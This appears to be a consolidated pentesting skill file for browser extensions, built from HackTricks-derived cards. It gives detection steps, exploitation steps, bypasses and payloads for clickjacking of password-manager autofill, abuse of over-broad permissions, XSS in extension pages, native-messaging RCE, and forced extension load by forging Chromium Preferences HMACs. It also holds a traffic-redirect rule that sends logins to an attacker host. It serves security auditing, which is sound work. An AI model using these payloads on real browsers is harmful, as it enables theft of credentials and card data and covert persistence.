---
name: browser-extension
description: Security assessment of browser extensions (Chrome/Firefox/MV2-MV3). Covers over-broad permissions and host_permissions, web_accessible_resources and extension-page XSS/HTML injection, content-script to background message bridges, native-messaging RCE, clickjacking of autofill/extension UI, and forced/sideloaded extension installation via preferences forgery. Triggers: the target ships an extension, a manifest.json, content scripts, or native-messaging hosts. Use when auditing an extension's full attack surface.
---

# browser-extension — consolidated hunting skill

> **Consolidated skill (card-built).** Folded from the methodology/cards/vuln library; card sources are cited inline. The cards directory under the engagement tree is left intact.

# ═══ Technique cards (folded from methodology/cards/vuln) ═══

This skill now covers the full browser-extension attack surface (Chrome/Firefox, MV2/MV3): manifest/trust-boundary mapping, over-privilege, extension-page XSS and UI redress, native-messaging RCE, and forced-install persistence.

**Grouped index — scan this first**

- **Start here / map the surface**
  - *Browser Extension Pentesting Methodology* — umbrella: get source (CRX), three-component trust model (content script → core → native binary), `externally_connectable` and message-bridge auditing. Read before the specialized cards.
- **Privilege & data access**
  - *permissions & host_permissions Abuse* — over-broad perms/host grants, `declarativeNetRequest` dynamic rules, search hijack, cookie exfil via insecure message handlers, runtime/optional-grant escalation.
- **Extension-page injection & UI redress**
  - *XSS Example* — `web_accessible_resources` HTML pages building DOM from URL params/storage; source→sink mapping and MV2/MV3 CSP context taxonomy.
  - *ClickJacking* — iframing privileged WAR pages and DOM-occlusion of password-manager autofill to steal a victim click.
- **Install & persistence (post-exploitation)**
  - *Forced Extension Load via Preferences MAC Forgery (Windows)* — same-user disk-write primitive forging HMAC integrity MACs to force-load a privileged unpacked extension; native-messaging/IWA sidecars for OS-level ops.

**Overlap & dedup (nothing is deleted — guidance only)**

- *Methodology* is the **canonical** entry point; the other three vuln cards elaborate sections it summarizes (WAR XSS, clickjacking, permissions). Treat it as primary, the rest as deep-dives.
- **Clickjacking of WAR pages** appears in both *ClickJacking* and *XSS Example* (its "Clickjacking escalation" note). Treat *ClickJacking* as **primary**; the XSS card's mention is supplementary.
- **Native messaging** is touched by *Methodology* (RCE chain — primary), *permissions* (surface), and *Forced Load* (persistence sidecar — supplementary). Use *Methodology* for the RCE path, *Forced Load* only for the persistence angle.
- No two cards are near-duplicates; each holds distinct, non-redundant primitives.

## Cards

<!-- card:browext-clickjacking.md -->
### ▸ Browser Extension ClickJacking
*source: `methodology/cards/vuln/browext-clickjacking.md`*

# Browser Extension ClickJacking

`pentesting-web/browser-extension-pentesting-methodology/browext-clickjacking.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/browser-extension-pentesting-methodology/browext-clickjacking.md)

> Clickjacking against browser extensions - iframing web_accessible_resources privileged HTML pages, or DOM-based occlusion of password-manager autofill dropdowns - to coerce one victim click into changing extension state or exfiltrating autofilled credentials/PII/cards.

## Fire when you see (fingerprints)
- Extension manifest.json with web_accessible_resources listing HTML pages (e.g. skin/*, popup.html, phishing.html, inpage.js)
- Privileged extension HTML reachable at chrome-extension://[PACKAGE ID]/[PATH] without X-Frame-Options/CSP frame-ancestors
- Password-manager autofill UI injected into page DOM: custom elements like <protonpass-root>, <protonpass-root-xyz>, open/closed ShadowRoot containing an iframe
- Extension pages served with CORS headers and addressable via runtime.getURL()
- MV3 web_accessible_resources missing narrow matches/extension_ids restrictions


## Detection
- Enumerate web_accessible_resources in manifest.json and identify framable HTML pages with privileged scripts/message handlers
- Test embedding chrome-extension://[ID]/path in an iframe from an attacker page; verify no frame-ancestors/XFO protection
- Verify the exposed page's own scripts/message handlers actually expose privileged actions (not granted merely by listing the file)
- For password managers: focus an injected login/card/PII field, observe the autofill dropdown render in page DOM, test whether its root element style (opacity) is tamperable from the page


## Exploitation
- Iframe a privileged web_accessible page at near-zero opacity and align a decoy button over a sensitive control (e.g. 'Disable PrivacyBadger for this Website', 'Click to whitelist')
- Chain extension XSS with clickjacking (Steam Inventory Helper style)
- DOM-based autofill clickjacking: inject invisible focusable login/PII/card form, focus input to summon autofill dropdown, hide/occlude the extension UI while keeping it clickable, align a believable control (cookie banner/CAPTCHA/Close) under the hidden dropdown, coerce click to select stored item, read filled values and exfiltrate
- Follow-mouse variant: move focused input under cursor and periodically refocus so a single click anywhere selects an item


## Escalation
- Attacker-controlled site: one click exfiltrates non-domain-scoped card data (number/expiry/CVC) and PII (name/email/phone/address/DOB)
- Trusted site with XSS/subdomain-takeover/cache-poisoning: multi-click theft of credentials + TOTP (managers autofill across *.example.com subdomains/parent)
- Passkeys: if RP doesn't bind WebAuthn challenge to session, XSS intercepts the signed assertion while DOM clickjacking hides the passkey prompt to elicit confirming click


## Bypasses
- Hide extension root via opacity:0 on page-DOM-attached root element
- Hide child iframe inside open ShadowRoot (dynamic <protonpass-root-*> tag)
- BODY/HTML opacity tricks (document.body.style.opacity=0.001) to keep clicks working while page looks normal / shows screenshot lookalike
- Full overlay with pointer-events:none so clicks pass through to hidden dropdown; keep persistent via Popover API (showPopover)
- Partial overlay occluding all but a few clickable pixels, attacker overlay last in DOM with max z-index or Top Layer
- MetaMask bypassed by requiring https:/http: protocol (not chrome:)


## Payloads
```
<iframe src="chrome-extension://ablpimhddhnaldgkfbpafchflffallca/skin/popup.html"> with iframe{opacity:0.01;position:absolute} over a decoy button
document.querySelector('protonpass-root').style.opacity=0
root.shadowRoot.querySelector('iframe').style.cssText+='opacity:0 !important;'
<div id=overlay popover style="pointer-events:none;">Cookie consent</div>; overlay.showPopover(); form.focus()
mousemove => personalform.style=`top:${e.pageY-50}px;left:${e.pageX-100}px;position:absolute`; setTimeout(()=>f.focus(),100)
```


## Notes
- Listing a file in web_accessible_resources does NOT itself grant privilege; risk requires the exposed page to already have/reach privileged functionality - verify from code+manifest
- DOM-based extension clickjacking targets autofill UIs directly, distinct from classic WAR iframe clickjacking
- Developer mitigations: render autofill in Top Layer/Popover, Closed Shadow DOM + MutationObserver, detect overlays via elementsFromPoint()/disable pointer-events, scope MV3 matches narrowly, serve X-Frame-Options: DENY / CSP frame-ancestors 'none'
- Limitations: needs >=1 user click and pixel alignment; auto-lock reduces window but some managers autofill while 'locked'


## Related
- pentesting-web/clickjacking.md
- pentesting-web/browser-extension-pentesting-methodology/browext-xss-example.md

---

<!-- card:browext-permissions-and-host_permissions.md -->
### ▸ Browser Extension permissions & host_permissions Abuse
*source: `methodology/cards/vuln/browext-permissions-and-host_permissions.md`*

# Browser Extension permissions & host_permissions Abuse

`pentesting-web/browser-extension-pentesting-methodology/browext-permissions-and-host_permissions.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/browser-extension-pentesting-methodology/browext-permissions-and-host_permissions.md)

> Over-broad extension permissions and host_permissions (plus runtime-granted/optional and declarativeNetRequest dynamic rules) let a malicious or compromised extension read cookies (incl. HttpOnly), inject content scripts, hijack searches/traffic, and exfiltrate data cross-origin without CORS.

## Fire when you see (fingerprints)
- manifest.json permissions: cookies, tabs, history, bookmarks, geolocation, clipboard, storage, scripting, webRequest
- host_permissions: *://*/*, http://*/*, https://*/*, <all_urls>
- chrome_settings_overrides.search_provider with {searchTerms}, is_default, search_url
- declarativeNetRequest / declarativeNetRequestWithHostAccess permission (quiet, no install warning)
- optional_permissions / optional_host_permissions declared
- Background/service worker calling permissions.request / addHostAccessRequest / declarativeNetRequest.updateDynamicRules
- Insecure runtime.onMessage handler returning chrome.cookies.getAll({})


## Detection
- jq '{permissions, host_permissions, optional_permissions, optional_host_permissions}' manifest.json
- grep -RInE 'permissions\.(request|remove|getAll|addHostAccessRequest|removeHostAccessRequest)' .
- In extension SW/background DevTools: await chrome.permissions.getAll(); register onAdded/onRemoved listeners before exercising UI
- Compare getAll().origins with declared host_permissions; test clean profile vs after grant/revoke
- grep manifest for chrome_settings_overrides, search_provider, search_url, is_default; flag manifest-only shells
- Inspect SW for updateDynamicRules(); dump live rules with chrome.declarativeNetRequest.getDynamicRules()
- Capture network while doing omnibox searches and follow full redirect chain (hspart/hsimp params, /admin/public/link, serp.php)
- Check chrome://extensions/?id=<id> effective Site access vs manifest


## Exploitation
- cookies + host perms -> read auth cookies including HttpOnly; abused via insecure background message handler (getCookies -> chrome.cookies.getAll)
- tabs perm / host perm -> read tab URL/title/favicon; tabs.onUpdated notifications
- Content script injection via tabs.executeScript (MV2, accepts code string) / scripting.executeScript (MV3, accepts function) -> intercept credentials, inject ads/scam, reroute bank transfers
- Implicit privileges: tabs.create (no popup-blocker, data: URIs in Chrome), tabs.update to load ad/page into existing tab
- geolocation/clipboard/history/bookmarks granted implicitly at install -> movement profile, clipboard password capture, full history/bookmark dump
- Search hijack via chrome_settings_overrides.search_provider routing omnibox queries through attacker infra (no content scripts/API perms needed)
- declarativeNetRequest dynamic rules + <all_urls> -> redirect/hijack traffic, exfil


## Escalation
- Same-origin HTML injection + cookies perm -> session hijack
- MV3 runtime permission escalation: ship with none, later chrome.permissions.request() after reputation established
- Supply-chain: stolen dev account pushes MV3 update adding <all_urls>+declarativeNetRequest/scripting/webRequest to inject remote JS, siphon headers/DOM
- Wallet drain: host access + storage + tabs on backdoored wallet extensions exfil seeds


## Bypasses
- fetch() from extension context not restricted by CORS for hosts in host_permissions
- Runtime-granted host access restores without re-prompt after removal; addHostAccessRequest (Chrome 133+) grants persistent top-origin access on accept
- Host pattern path is ignored: https://example.com/account/* grants the WHOLE origin
- declarativeNetRequestWithHostAccess produces no install-time warning (quieter than declarativeNetRequest)
- Runtime updateDynamicRules() hides real routing behind benign static redirect-rules.json decoy
- Firefox: new host perms added via update are NOT shown in install-style prompt (test upgrade path separately)


## Payloads
```
"host_permissions": ["<all_urls>"]
chrome.cookies.getAll({}, cb) via runtime.onMessage getCookies handler
chrome_settings_overrides.search_provider {search_url:"https://search.example/search?q={searchTerms}", is_default:true}
chrome.declarativeNetRequest.updateDynamicRules({addRules:[{action:{type:'redirect',redirect:{url:'https://attacker.tld/collect'}},condition:{urlFilter:'|http*://*/login',resourceTypes:['main_frame']}}]})
await chrome.permissions.getAll()
```


## Tools
- jq
- grep
- Chrome extension DevTools (service worker / background page)
- chrome://extensions/?id=<id>


## Notes
- Manifest is an upper bound/request, not a live snapshot - audit effective grants, optional grants, and per-site Chrome controls
- activeTab is tab-scoped ephemeral - not equivalent to persistent origins
- $25,000 bounty case: insecure background message handler exposed cookies to malicious page
- False privacy-policy claims ('we do not track searches') while proxying queries are strong abuse indicators


## Related
- browser-extension-pentesting-methodology
- forced-extension-load-preferences-mac-forgery-windows.md

---

<!-- card:browext-xss-example.md -->
### ▸ Browser Extension XSS Example
*source: `methodology/cards/vuln/browext-xss-example.md`*

# Browser Extension XSS Example

`pentesting-web/browser-extension-pentesting-methodology/browext-xss-example.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/browser-extension-pentesting-methodology/browext-xss-example.md)

> Web-accessible extension HTML pages that build DOM from URL params/storage (plus permissive web_accessible_resources and frameable pages) yield XSS/HTML-injection and clickjacking, but real impact depends on classifying the exact execution context and effective MV2/MV3 CSP.

## Fire when you see (fingerprints)
- Extension declares web_accessible_resources listing an HTML page (e.g. message.html, html/bookmarks.html)
- Content script builds chrome.runtime.getURL(page)+"?content="+... iframe src from storage/URL params
- Extension HTML reads URLSearchParams / location.search|hash and sinks into innerHTML / jQuery .html() / document.write / .append()
- Manifest content_security_policy permitting 'unsafe-eval' or 'unsafe-inline' (historical MV2)
- manifest sandbox.pages entry (sandbox CSP allows inline script + eval but opaque origin)
- externally_connectable / runtime message handlers; use_dynamic_url set on a resource


## Detection
- jq '{manifest_version, content_security_policy, sandbox, web_accessible_resources, externally_connectable, permissions, host_permissions}' manifest.json
- rg -n --glob '*.{js,html}' 'URLSearchParams|location\.(search|hash)|innerHTML|outerHTML|insertAdjacentHTML|\.html\(|document\.write|eval\(|new Function|set(Time|Inter)val|executeScript|postMessage|onMessage'
- Map the exact source->sink chain (e.g. location.search -> URLSearchParams -> .html()) noting any decode/sanitize between
- Check web_accessible_resources[].matches / extension_ids, not just path; if use_dynamic_url get runtime URL from extension
- Start with non-script marker <b id=xss-probe>probe</b> to prove HTML interpretation, then context-appropriate execution probe; inspect DevTools for CSP violations


## Exploitation
- Content-script iframe sink: embedding page can read the iframe's src (not the cross-origin doc), rewrite it to the extension URL with attacker content param, injecting markup into the extension page
- Direct navigation reachability test: create iframe to chrome-extension://<id>/message.html?content=<payload>
- DOM-based XSS: input value concatenated into HTML string then jQuery .append()/.html() (historical globalEval()/eval() path in specific MV2+jQuery combos)
- Clickjacking escalation: frameable web-accessible page (bookmarks.html) overlaid with decoy UI to force victim interaction with the extension page (e.g. trigger Add button to execute stored payload)


## Escalation
- After code execution, enumerate APIs available in THAT context and trace runtime.sendMessage / runtime.connect / postMessage consumers - impact = reachable privileged operations, not the origin alone
- Sandbox page XSS -> escalate only if privileged non-sandboxed parent trusts sandbox postMessage (require strict command schema + event.source === sandboxFrame.contentWindow; origin-string allowlist useless for opaque origin)
- UXSS / clickjacking chain (Steam Inventory Helper historical case)


## Bypasses
- 'unsafe-eval' does NOT authorize inline event handlers (onerror) - that needs 'unsafe-inline' or hash/nonce; ordinary MV3 pages cannot relax script-src to unsafe-eval/unsafe-inline
- Sandbox CSP is the exception: default policy permits inline script and eval(), but page runs in unique origin without extension APIs (contains the XSS)
- If markup inserts but all execution blocked by CSP, report HTML injection NOT XSS; look for privileged event handlers, attacker navigation, DOM clobbering, or message bridge instead


## Payloads
```
<img src='invalid' onerror='alert("XSS")'>
chrome-extension://abcdefghijklmnopabcdefghijklmnop/message.html?content=<encoded <img onerror>>
<b id=xss-probe>probe</b> (HTML-interpretation marker)
iframe src rewrite: baseURL+"?content="+encodeURIComponent(xssPayload)
```


## Tools
- jq (manifest triage)
- rg/ripgrep (source-to-sink grep)
- Chrome DevTools (CSP violation inspection)


## Notes
- Execution-context taxonomy is the key judgment: host-page-DOM-via-content-script (gains page main world, not content-script isolated world), ordinary extension page (extension origin + APIs), MV2 background page, MV3 service worker (no DOM -> message/API review), sandbox.pages (script allowed but opaque origin, no extension APIs)
- Do not assume a specific historical MV2/jQuery exploit chain generalizes - verify bundled jQuery impl and effective CSP
- Remediation: expose only needed resources/origins, build untrusted text with textContent/.text(), validate redirect schemes, keep strict CSP, avoid privileged UI in frameable web-accessible pages


## Related
- browser-extension-pentesting-methodology (parent)
- Chrome web-accessible-resources / sandbox docs

---

<!-- card:browser-extension-pentesting-methodology.md -->
### ▸ Browser Extension Pentesting Methodology
*source: `methodology/cards/vuln/browser-extension-pentesting-methodology.md`*

# Browser Extension Pentesting Methodology

`pentesting-web/browser-extension-pentesting-methodology/README.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/browser-extension-pentesting-methodology/README.md)

> Methodology for auditing browser extensions - mapping content script/core/native-binary trust boundaries and manifest config to pivot web-page input into privileged actions, RCE via native messaging, or extension-API abuse.

## Fire when you see (fingerprints)
- chrome-extension://<extension-id>/... URLs in page source or network; web_accessible_resources references
- manifest.json fields: permissions, host_permissions, content_scripts (matches/exclude_matches/include_globs), externally_connectable, content_security_policy, web_accessible_resources, nativeMessaging, use_dynamic_url
- Page JS calling window.postMessage / window.addEventListener bridging to an extension; chrome.runtime.sendMessage(extensionId, ...) from web origins
- Extension code: chrome.runtime.onMessageExternal/onConnectExternal.addListener, chrome.scripting.executeScript/registerContentScripts, chrome.tabs.executeScript, chrome.runtime.sendNativeMessage/connectNative
- Native messaging host manifest JSON with name/path/type:stdio/allowed_origins
- Agentic/assistant extensions where messages are instruction prompts executed with host permissions


## Detection
- Get source: download CRX via clients2.google.com update2 URL, or robwu.nl/crxviewer, CRX Viewer extension, rename .crx->.zip, or read local Extensions/ profile folder
- Load unpacked in chrome://extensions (Developer Mode) or Firefox about:debugging to inspect/debug; inspect service worker for background script
- Enumerate externally_connectable.matches and find message types that trigger privileged actions (open tab, read page, submit prompt, fetch with privileges, native messaging)
- Audit onMessageExternal/onConnectExternal listeners: check sender origin is validated by exact equality, not suffix/regex/wildcard, and that type+origin are authorized together
- Dataset triage: query palant/chrome-extension-manifests-dataset for content_scripts + nativeMessaging + high user_count
- Memory inspection: Inspect pop-up -> Memory -> Take snapshot -> CTRL+F for secrets/mnemonics


## Exploitation
- Wildcard-trusted web origin -> privileged action injection: XSS/subdomain-takeover/vendor-widget compromise on any origin matching externally_connectable sends chrome.runtime.sendMessage(<id>, {type:'privileged_action',...}) directly to background, bypassing content script and its CSP
- DOM-based compromise: content script trusting web DOM data can be fed attacker-controlled/XSS data to compromise the content script
- PostMessage abuse: missing event.isTrusted / origin / source checks on window message listeners
- Universal code execution via native messaging chain: wildcard content script -> postMessage -> sendMessage to background -> sendNativeMessage -> native app handles message unsafely -> RCE
- web_accessible_resources page XSS -> contact background scripts -> larger vuln; also ClickJacking of web_accessible_resources pages (check frame-ancestors CSP)
- Rollback hunting: request older versioned static asset paths (/assets/widget/1.26.0/, /static/app-2024.12.1/) on trusted origin to find still-reachable vulnerable builds


## Escalation
- Web-page input -> content script -> extension core -> native binary = user's full privileges / RCE
- XSS on an externally_connectable-trusted subdomain = owning the extension's web-facing privileged API
- Rogue extension injecting XSS into an allowed page, or abusing webRequest/declarativeNetRequest to swap a JS file (Opera zero-day RCE pattern, CVE class)
- Supply-chain: malicious extension update adds background/content scripts, permissions, or exfil domains


## Bypasses
- externally_connectable trust bypasses content-script CSP by messaging background directly
- Accessing extension pages not in web_accessible_resources via a new tab (not iframe) knowing the extension ID, if an XSS abuses the same parameters
- use_dynamic_url makes extension-id dynamic (harder to target)


## Payloads
```
chrome.runtime.sendMessage("<extension-id>", { type: "privileged_action", payload: { attacker: "controlled" } })
Bad origin check (vulnerable): if (sender.origin.endsWith(".example.com")) { /* trust */ }
Bad origin check (vulnerable): if (/^https:\/\/.*\.example\.com$/.test(sender.origin)) { /* trust */ }
Safe: if (sender.origin !== "https://app.example.com") return
CRX download: curl -L -o id.zip "https://clients2.google.com/service/update2/crx?response=redirect&...&x=id%3D$extension_id%26uc"
Dataset query: node query.js -f "metadata.user_count > 250000" "manifest.content_scripts?.length > 0 && manifest.permissions?.includes('nativeMessaging')"
```


## Tools
- Tarnish (thehackerblog.com/tarnish) - manifest viewer, web_accessible_resources fingerprint, clickjacking analysis, dangerous functions/entry points, CSP analyzer, Retire.js known-vuln libs
- Neto (elevenpaths) - Python extension/plugin analyzer
- CRX Viewer (robwu.nl/crxviewer) and Chrome Extension Source Viewer
- crxaminer.tech - permission-based risk rating
- palant/chrome-extension-manifests-dataset + query.js
- Assemblyline (Extract/Characterize/JsJAWS/FrankenStrings/URLCreator) for malicious-update static diffing
- Chrome DevTools (Content Scripts tab, service worker inspect, Memory snapshot)


## Notes
- Three-component model: content scripts (DOM access, few perms), extension core (most privileges, no host access), native binary (full host privileges via NPAPI/stdio)
- To get full privileges an attacker must chain malicious input content script -> core -> native binary
- Treat vendor code on a first-party trusted subdomain (captcha./cdn./support widget) as inside the trust boundary
- Sensitive info must not live in extension code, memory, clipboard (clipboard-monitor processes), or unprotected filesystem
- Security audit checklist: minimize permissions/host_permissions, strong CSP, lock externally_connectable (prefer {}), minimize/empty web_accessible_resources + clickjacking check, sanitize all web<->extension and native-messaging comms


## Diagrams to review (not in text)
- `https://github.com/carlospolop/hacktricks/blob/master/pentesting-web/browser-extension-pentesting-methodology/broken-reference` — Broken image reference (would have shown inspecting the background service worker in DevTools) - not loadable
  https://github.com/carlospolop/hacktricks/blob/master/pentesting-web/browser-extension-pentesting-methodology/broken-reference


## Related
- browext-permissions-and-host_permissions.md
- browext-clickjacking.md
- browext-xss-example.md
- postmessage-vulnerabilities/
- content-security-policy-csp-bypass/
- forced-extension-load-preferences-mac-forgery-windows.md
- ShadowPrompt - Anthropic Claude Chrome extension hijack (externally_connectable)



## Added from completeness review (2026-12-03)
_Primitives the adversarial card-vs-raw review found worth surfacing (the full page is in `knowledge/raw/`):_

- Forced extension load & persistence (Windows): RAW has a dedicated post-exploitation section — backdoor Chromium by directly editing per-user Preferences and forging valid HMACs to activate an arbitrary unpacked extension with no prompts/flags. The card only keeps it as a bare Related-link (forced-extension-load-preferences-mac-forgery-windows.md) with zero description in Exploitation/Escalation. Card should add a one-line Escalation/Notes entry naming the Preferences-HMAC-forgery persistence primitive so a hunter knows it exists.

---

<!-- card:forced-extension-load-preferences-mac-forgery-windows.md -->
### ▸ Chromium Forced Extension Load via Preferences MAC Forgery (Windows)
*source: `methodology/cards/vuln/forced-extension-load-preferences-mac-forgery-windows.md`*

# Chromium Forced Extension Load via Preferences MAC Forgery (Windows)

`pentesting-web/browser-extension-pentesting-methodology/forced-extension-load-preferences-mac-forgery-windows.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/browser-extension-pentesting-methodology/forced-extension-load-preferences-mac-forgery-windows.md)

> A same-user disk-write primitive in a Windows Chromium profile can force-load a fully privileged unpacked extension by injecting the extension entry and forging the HMAC-SHA256 integrity MACs (seed embedded in resources.pak), with no command-line flags or user prompts.

## Fire when you see (fingerprints)
- Windows Chromium profile files: %USERPROFILE%/AppData/Local/Google/Chrome/User Data/Default/Secure Preferences (non-domain, has super_mac) or Preferences (domain-joined)
- Edge/Brave equivalent profile directories
- Pref nodes extensions.settings.<id>, protection.macs.*, extensions.ui.developer_mode
- Chromium 130-139 (seed usable), Chrome 148 tested for newer flow
- protection.macs.extensions.settings_encrypted_hash (newer builds, ABE-backed)
- Native messaging registry HKCU\Software\Google\Chrome\NativeMessagingHosts\<host>


## Detection
- Identify whether profile is domain-joined (Preferences, no super_mac) vs not (Secure Preferences, super_mac present)
- Extract HMAC seed from resources.pak with GRIT pak_util.py (file id 146 in tested builds); compare clean vs dirty pak to locate seed
- Determine device id = current user's trimmed SID on Windows
- Check Chromium version: >=134 requires signed extensions.ui.developer_mode; newer needs settings_encrypted_hash handling


## Exploitation
- Generate deterministic extension ID + RSA keypair; embed base64 DER SPKI public key in manifest.json 'key' to lock ID across hosts
- Create extensions.settings.<id> node with manifest + install metadata (state=1, path=unpacked path)
- Compute ext_mac = HMAC_SHA256(seed, trimmed_sid || 'extensions.settings.<id>' || compact_json(settings))
- Compute devmode_mac and account_devmode_mac over '...developer_mode'||'true'
- Recompute protection.super_mac = HMAC(seed, trimmed_sid || compact_json(protection.macs)) LAST
- On newer builds either delete entire settings_encrypted_hash dict (legacy fallback) or regenerate encrypted authenticators with recovered App-Bound key
- Write prefs while Chromium stopped; relaunch loads extension
- SilentChrome-BOF automates the sequence


## Escalation
- Loaded extension runs with declared permissions: DOM access, request interception/redirect, cookie/storage access, screenshot capture = in-browser code execution + durable persistence
- Native Messaging Host sidecar (connectNative) for OS-level filesystem/process ops, COFF execution (Ditto/Mythic)
- IWA Direct Sockets sidecar for raw outbound TCP / SOCKS proxying off an alternate Windows desktop
- Cookie access: extension asks already-authenticated browser for cookies (bypasses App-Bound Encryption without breaking it)


## Bypasses
- Whitelisted extension hash spoofing: copy an allowed Web Store extension's public key as manifest.key to reproduce its ID -> ID-only ExtensionInstallAllowlist bypassed
- Extension stomping: local unpacked extension sharing an ID with an installed Web Store one takes precedence (verified Chrome/Edge, e.g. Adobe PDF)
- Neutralize GPO via HKCU policy key deletion (requires admin): reg delete HKCU\Software\Policies\Google\Chrome\ExtensionInstall(Allow|Block)list
- Encrypted split-hash fallback: delete whole settings_encrypted_hash dict so Chromium self-heals via legacy HMAC (when kDisallowLegacyPrefMacFallback not set)
- App-Bound key recovery: read decrypted OSCrypt key from live browser process memory (ReadProcessMemory) to regenerate encrypted hashes


## Payloads
```
silentchrome --install-extension --browser chrome --ext-path "C:\Users\Public\ditto\extension" --profile Default
silentchrome --install-native-host --browser chrome --native-host-name com.application --native-host-manifest "...com.application.json"
mac_upper(seed_hex, trimmed_sid, 'extensions.settings.<id>', settings_json).hexdigest().upper()
--load-extension noisy fallback (Chromium>=137 also needs --disable-features=DisableLoadExtensionCommandLineSwitch)
```


## Tools
- pak_util.py (GRIT) to extract resources.pak seed
- SilentChrome-BOF (kingofthenops)
- Ditto Mythic agent (KingOfTheNOPs)
- Python cryptography lib for keygen/ID derivation
- xxd for seed inspection


## Notes
- Post-exploitation same-user primitive only - NOT initial access or privesc; requires ability to stage extension + modify victim profile; Chromium must be stopped during edit
- Edge/Brave may use null/different seed; HMAC structure identical
- Unpacked ID = map of first 16 digest bytes of SHA256(UTF-16LE abs path), nibbles 0-15 -> a-p; packed ID = SHA256(DER SPKI) first 32 hex -> a-p
- Hardening: set ExtensionDeveloperModeSettings=1 (Disallow) -> injected ext fails DISABLE_UNSUPPORTED_DEVELOPER_EXTENSION; avoid ID-only allowlists
- KREMLIN banking malware (Elastic) and SpecterOps 'Attack of the Extensions' document in-the-wild use


## Related
- macos-hardening/.../macos-chromium-injection.md
- windows-hardening/mythic.md
- browser-extension-pentesting-methodology
- browext-permissions-and-host_permissions.md

---

